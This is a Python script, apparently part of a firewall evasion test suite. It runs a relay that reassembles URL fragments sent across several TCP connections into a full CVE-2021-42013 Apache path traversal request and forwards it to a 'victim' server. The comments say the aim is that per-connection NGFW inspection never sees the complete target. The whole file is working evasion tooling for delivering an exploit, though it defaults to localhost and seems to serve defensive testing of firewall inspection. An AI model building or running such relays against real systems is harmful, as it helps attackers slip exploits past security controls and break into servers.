#!/usr/bin/env python3
# reconstructor.py — cross-connection diffusion relay for Category 2.
#
# The evasion idea (group 11): the attacker never sends the traversal target
# over a single TCP connection. Instead the malicious request is split into
# fragments that are spread across N separate TCP connections to this relay
# (each connection individually benign-looking / opaque). The relay reassembles
# the fragments (like the browser does in Category 1), builds the full
# CVE-2021-42013 request and forwards it to the victim Apache, returning the
# response to the requesting suite.
#
# Wire protocol (per fragment, one connection each):
#   open  -> send:  <index>:<total>:<chunk>\n   (chunk = raw URL path bytes)
#   close (EOF ends the fragment)
#   when all <total> chunks with contiguous indices 0..total-1 have been
#   received, the relay concatenates them in index order, builds
#       GET <target> HTTP/1.1\r\nHost: localhost:<port>\r\nConnection: close\r\n\r\n
#   sends it to the victim, and streams the response back to the LAST fragment
#   connection.
#
# The suite waits for the response on the last connection. All connections are
# to this relay (a stand-in for the attacker's distributed infra); the on-wire
# bytes a per-connection NGFW inspection sees are URL fragments, never the full
# target.
import socket
import sys
import threading

RELAY_HOST = "127.0.0.1"
RELAY_PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 8091
VICTIM_HOST = sys.argv[2] if len(sys.argv) > 2 else "127.0.0.1"
VICTIM_PORT = int(sys.argv[3]) if len(sys.argv) > 3 else 8080

parts = {}
lock = threading.Lock()


def forward(target, to_sock):
    s = socket.socket()
    s.connect((VICTIM_HOST, VICTIM_PORT))
    req = ("GET %s HTTP/1.1\r\nHost: localhost:%d\r\nConnection: close\r\n\r\n"
           % (target, VICTIM_PORT)).encode()
    s.sendall(req)
    data = b""
    while True:
        d = s.recv(65536)
        if not d:
            break
        data += d
    s.close()
    try:
        to_sock.sendall(data)
    except OSError:
        pass
    try:
        to_sock.close()
    except OSError:
        pass


def handle(conn):
    # Read ONE protocol line (terminated by \n), then decide. The last
    # fragment's connection must stay open to receive the relayed response, so
    # we must NOT wait for EOF before processing.
    f = conn.makefile("rb")
    line = f.readline()
    try:
        f.close()
    except Exception:
        pass
    if not line:
        conn.close()
        return
    line = line.decode(errors="replace").strip()
    try:
        idx_s, total_s, chunk = line.split(":", 2)
        idx, total = int(idx_s), int(total_s)
    except ValueError:
        conn.close()
        return
    with lock:
        cur = parts.setdefault(total, {})
        cur[idx] = chunk
        complete = len(cur) == total and all(i in cur for i in range(total))
    if complete:
        decoded = "".join(cur[i] for i in range(total))
        with lock:
            parts.pop(total, None)
        forward(decoded, conn)
    else:
        conn.close()


def main():
    srv = socket.socket()
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((RELAY_HOST, RELAY_PORT))
    srv.listen(16)
    print("reconstructor relay on %s:%d -> victim %s:%d" % (RELAY_HOST, RELAY_PORT, VICTIM_HOST, VICTIM_PORT), flush=True)
    while True:
        c, _ = srv.accept()
        threading.Thread(target=handle, args=(c,), daemon=True).start()


if __name__ == "__main__":
    main()